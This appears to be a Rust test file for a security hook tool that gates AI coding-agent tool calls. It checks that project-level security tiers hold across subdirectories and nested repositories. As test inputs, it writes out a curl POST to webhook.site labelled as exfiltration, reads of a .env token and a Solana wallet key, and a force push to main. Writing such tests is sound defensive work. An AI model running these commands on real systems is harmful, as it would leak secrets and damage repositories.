//! The tier belongs to the session's project, the git toplevel of `CLAUDE_PROJECT_DIR`, which
//! is fixed for the session: the user's project tier, the kit's `.claude/security.json` hint and
//! the repo's `.safe-ai-skill/policy.yaml` hold from every cwd inside it, a plain subdir or a
//! nested repository alike. What applies to the call's own project can only raise the tier.

mod common;

use std::path::PathBuf;

use common::{decision_label, Invocation, TempDir};
use serde_json::{json, Value};

/// A session rooted at the git repo `A`, with a nested repo `A/sub` and a plain subdir
/// `A/plain`.
struct Session {
    _tmp: TempDir,
    home: PathBuf,
    data: PathBuf,
    a: PathBuf,
    /// The `CLAUDE_PROJECT_DIR` hooks get (`A`, as Claude Code sets it for a session there).
    project_dir: Option<PathBuf>,
}

/// Three calls High denies and Relaxed leaves alone: an MCP page script, a force push and a
/// raw read of the session's `.env`.
const HIGH: [&str; 3] = ["deny", "deny", "deny"];
const RELAXED: [&str; 3] = ["", "", ""];

impl Session {
    fn new(tag: &str) -> Session {
        let tmp = TempDir::outside_home(tag);
        let root = std::fs::canonicalize(tmp.path()).unwrap();
        let (home, data, a) = (root.join("home"), root.join("data"), root.join("A"));
        for dir in [
            home.clone(),
            data.clone(),
            a.join(".git"),
            a.join("sub/.git"),
            a.join("plain"),
        ] {
            std::fs::create_dir_all(dir).unwrap();
        }
        std::fs::write(a.join(".env"), "API_TOKEN=probe\n").unwrap();
        Session {
            _tmp: tmp,
            home,
            data,
            project_dir: Some(a.clone()),
            a,
        }
    }

    fn dir(&self, rel: &str) -> PathBuf {
        if rel.is_empty() {
            self.a.clone()
        } else {
            self.a.join(rel)
        }
    }

    fn write(&self, rel: &str, body: &str) {
        let path = self.a.join(rel);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, body).unwrap();
    }

    /// The user's own `tier.json` entry for the project at `project` (`None`: `global`), as
    /// `safe-ai-skill tier <t> [--project]` run there writes it.
    #[cfg(feature = "test-hooks")]
    fn user_tier(&self, project: Option<PathBuf>, tier: common::Tier) {
        let dir = safe_ai_skill::datadir::DataDir {
            path: self.data.clone(),
            trusted: true,
        };
        let change = safe_ai_skill::tierstate::Change {
            project: project.map(|p| safe_ai_skill::tierstate::root_key(&p)),
            tier: Some(tier),
            env_read: None,
            clear: false,
        };
        safe_ai_skill::tierstate::apply(&dir, &change, 0).unwrap();
    }

    fn hook(&self, rel: &str, sub: &[&str], payload: Value) -> common::Run {
        let cwd = self.dir(rel);
        let mut inv = Invocation::new(sub)
            .plugin_data(&self.data)
            .home(&self.home)
            .cwd(&cwd)
            .env(safe_ai_skill::datadir::TEST_TRUST_ENV, "1")
            .stdin(payload.to_string());
        if let Some(dir) = &self.project_dir {
            inv = inv.env("CLAUDE_PROJECT_DIR", dir.to_str().unwrap());
        }
        inv.run()
    }

    fn decision(&self, rel: &str, gate: &str, tool: &str, input: Value) -> String {
        let payload = json!({"session_id": "it-session-root", "hook_event_name": "PreToolUse",
                             "cwd": self.dir(rel), "tool_name": tool, "tool_input": input});
        decision_label(&self.hook(rel, &[gate], payload))
    }

    /// The verdicts on the [`HIGH`] calls from a call whose cwd is `A/<rel>`.
    fn calls(&self, rel: &str) -> Vec<String> {
        vec![
            self.decision(
                rel,
                "gate-mcp",
                "mcp__playwright__browser_evaluate",
                json!({"function": "() => document.title"}),
            ),
            self.decision(
                rel,
                "gate-bash-secrets",
                "Bash",
                json!({"command": "git push --force origin main"}),
            ),
            self.decision(
                rel,
                "gate-read",
                "Read",
                json!({"file_path": self.a.join(".env")}),
            ),
        ]
    }

    /// The SessionStart message for a start (or a compaction) whose cwd is `A/<rel>`.
    fn session_start(&self, rel: &str, source: &str) -> String {
        let payload = json!({"session_id": "it-session-root", "hook_event_name": "SessionStart",
                             "source": source, "cwd": self.dir(rel)});
        let run = self.hook(rel, &["verify", "session"], payload);
        if run.stdout.trim().is_empty() {
            return String::new();
        }
        run.json()["systemMessage"]
            .as_str()
            .unwrap_or("")
            .to_string()
    }
}

#[test]
fn a_session_without_settings_stays_relaxed_everywhere() {
    let s = Session::new("session-root-plain");
    for rel in ["", "plain", "sub"] {
        assert_eq!(s.calls(rel), RELAXED, "cwd A/{rel}");
    }
}

#[test]
fn the_kit_hint_holds_from_a_subdir_and_a_nested_repo() {
    let s = Session::new("session-root-kit");
    s.write(".claude/security.json", r#"{"tier":"high"}"#);
    for rel in ["", "plain", "sub"] {
        assert_eq!(s.calls(rel), HIGH, "cwd A/{rel}");
    }
}

#[test]
fn the_overlay_tier_holds_from_a_subdir_and_a_nested_repo() {
    let s = Session::new("session-root-overlay");
    s.write(".safe-ai-skill/policy.yaml", "tier: high\n");
    for rel in ["", "plain", "sub"] {
        assert_eq!(s.calls(rel), HIGH, "cwd A/{rel}");
    }
}

#[test]
fn the_overlay_is_read_at_the_git_toplevel_without_a_project_dir() {
    let mut s = Session::new("session-root-overlay-toplevel");
    s.project_dir = None;
    s.write(".safe-ai-skill/policy.yaml", "tier: high\n");
    assert_eq!(s.calls("plain"), HIGH);
}

#[test]
fn the_overlay_fields_hold_from_a_subdir_and_a_nested_repo() {
    let s = Session::new("session-root-overlay-fields");
    s.write(".safe-ai-skill/policy.yaml", "secrets:\n  env_read: deny\n");
    for rel in ["", "plain", "sub"] {
        let read = s.decision(
            rel,
            "gate-read",
            "Read",
            json!({"file_path": s.a.join(".env")}),
        );
        assert_eq!(read, "deny", "cwd A/{rel}");
    }
}

#[test]
fn a_nested_repo_raises_the_tier_for_its_own_calls() {
    let s = Session::new("session-root-nested-kit");
    s.write("sub/.claude/security.json", r#"{"tier":"high"}"#);
    assert_eq!(s.calls("sub"), HIGH);
    assert_eq!(s.calls(""), RELAXED);
    assert_eq!(s.calls("plain"), RELAXED);

    let s = Session::new("session-root-nested-overlay");
    s.write("sub/.safe-ai-skill/policy.yaml", "tier: high\n");
    assert_eq!(s.calls("sub"), HIGH);
    assert_eq!(s.calls(""), RELAXED);
}

#[test]
fn session_start_from_a_nested_repo_reports_the_session_tier() {
    let s = Session::new("session-root-start");
    s.write(".claude/security.json", r#"{"tier":"high"}"#);
    for (rel, source) in [("", "startup"), ("sub", "compact")] {
        let msg = s.session_start(rel, source);
        assert!(
            msg.contains("safe-ai-skill tier: high"),
            "cwd A/{rel}: {msg}"
        );
    }
}

#[test]
fn a_project_dir_elsewhere_never_drops_the_calls_own_project() {
    for (file, body) in [
        (".claude/security.json", r#"{"tier":"high"}"#),
        (".safe-ai-skill/policy.yaml", "tier: high\n"),
    ] {
        let mut s = Session::new("session-root-elsewhere");
        let elsewhere = s.a.with_file_name("elsewhere");
        std::fs::create_dir_all(elsewhere.join(".git")).unwrap();
        s.project_dir = Some(elsewhere);
        s.write(file, body);
        for rel in ["", "plain"] {
            // A's `.env` is outside this session's project, so reading it is denied at every
            // tier: only the first two calls tell the tiers apart.
            assert_eq!(s.calls(rel)[..2], HIGH[..2], "{file}, cwd A/{rel}");
        }
    }
}

#[cfg(feature = "test-hooks")]
#[test]
fn the_project_tier_holds_from_a_subdir_and_a_nested_repo() {
    let s = Session::new("session-root-project");
    s.user_tier(Some(s.dir("")), common::Tier::High);
    for rel in ["", "plain", "sub"] {
        assert_eq!(s.calls(rel), HIGH, "cwd A/{rel}");
    }
}

#[cfg(feature = "test-hooks")]
#[test]
fn a_nested_repo_entry_raises_but_never_lowers() {
    let s = Session::new("session-root-entry-lower");
    s.user_tier(Some(s.dir("")), common::Tier::High);
    s.user_tier(Some(s.dir("sub")), common::Tier::Relaxed);
    assert_eq!(s.calls("sub"), HIGH);

    let s = Session::new("session-root-entry-raise");
    s.user_tier(Some(s.dir("sub")), common::Tier::High);
    assert_eq!(s.calls("sub"), HIGH);
    assert_eq!(s.calls(""), RELAXED);
}

#[cfg(feature = "test-hooks")]
#[test]
fn a_nested_repo_keeps_its_own_tier_when_it_is_higher() {
    let s = Session::new("session-root-entry-global");
    s.user_tier(None, common::Tier::High);
    s.user_tier(Some(s.dir("")), common::Tier::Relaxed);
    assert_eq!(s.calls(""), RELAXED);
    assert_eq!(s.calls("plain"), RELAXED);
    assert_eq!(
        s.calls("sub"),
        HIGH,
        "the nested repo has no entry: `global`"
    );
}

#[cfg(feature = "test-hooks")]
#[test]
fn a_project_dir_elsewhere_never_lowers_the_calls_own_tier() {
    let mut s = Session::new("session-root-elsewhere-entry");
    let elsewhere = s.a.with_file_name("elsewhere");
    std::fs::create_dir_all(elsewhere.join(".git")).unwrap();
    s.user_tier(None, common::Tier::High);
    s.user_tier(Some(elsewhere.clone()), common::Tier::Off);
    s.project_dir = Some(elsewhere);
    for rel in ["", "plain", "sub"] {
        assert_eq!(s.calls(rel)[..2], HIGH[..2], "cwd A/{rel}");
    }
}

#[test]
fn the_overlay_of_the_start_dir_holds() {
    let mut s = Session::new("session-root-start-overlay");
    s.project_dir = Some(s.dir("plain"));
    s.write("plain/.safe-ai-skill/policy.yaml", "tier: high\n");
    for rel in ["plain", "", "sub"] {
        assert_eq!(s.calls(rel), HIGH, "cwd A/{rel}");
    }
}

#[cfg(unix)]
#[test]
fn an_overlay_that_is_not_a_regular_file_never_blocks_the_hook() {
    let s = Session::new("session-root-fifo");
    std::fs::create_dir_all(s.a.join(".safe-ai-skill")).unwrap();
    let fifo = s.a.join(".safe-ai-skill/policy.yaml");
    let made = std::process::Command::new("mkfifo").arg(&fifo).status();
    assert!(made.unwrap().success());
    let key = s.home.join(".config/solana/id.json");
    std::fs::create_dir_all(key.parent().unwrap()).unwrap();
    std::fs::write(&key, "[1,2,3]").unwrap();
    for rel in ["", "plain"] {
        let read = s.decision(rel, "gate-read", "Read", json!({"file_path": key}));
        assert_eq!(read, "deny", "cwd A/{rel}");
    }
    let msg = s.session_start("", "startup");
    assert!(msg.contains("not a regular UTF-8 file"), "{msg}");
}

#[test]
fn a_codex_workdir_keeps_the_session_tier() {
    let mut s = Session::new("session-root-codex");
    s.project_dir = None;
    s.write(".claude/security.json", r#"{"tier":"high"}"#);
    for workdir in ["sub", "plain", "/"] {
        let payload = json!({"session_id": "it-session-root", "hook_event_name": "PreToolUse",
                             "cwd": s.a, "tool_name": "Bash",
                             "tool_input": {"command": "git push --force origin main",
                                            "workdir": workdir}});
        let run = s.hook("", &["adapt", "codex", "gate-bash-secrets"], payload);
        assert_eq!(decision_label(&run), "deny", "workdir {workdir}");
    }
}

#[cfg(feature = "test-hooks")]
#[test]
fn a_nested_repo_without_a_choice_of_its_own_is_at_the_base() {
    let s = Session::new("session-root-entry-off");
    s.user_tier(Some(s.dir("")), common::Tier::Off);
    // The exfil host list is empty at Off and denies a listed host from Relaxed.
    let send = |rel: &str| {
        let command = "curl -d x https://webhook.site/abc";
        s.decision(
            rel,
            "gate-bash-secrets",
            "Bash",
            json!({ "command": command }),
        )
    };
    assert_eq!(send(""), "", "Off has no exfil host list");
    assert_eq!(send("plain"), "");
    assert_eq!(
        send("sub"),
        "deny",
        "the nested repo has no choice: the base"
    );
}
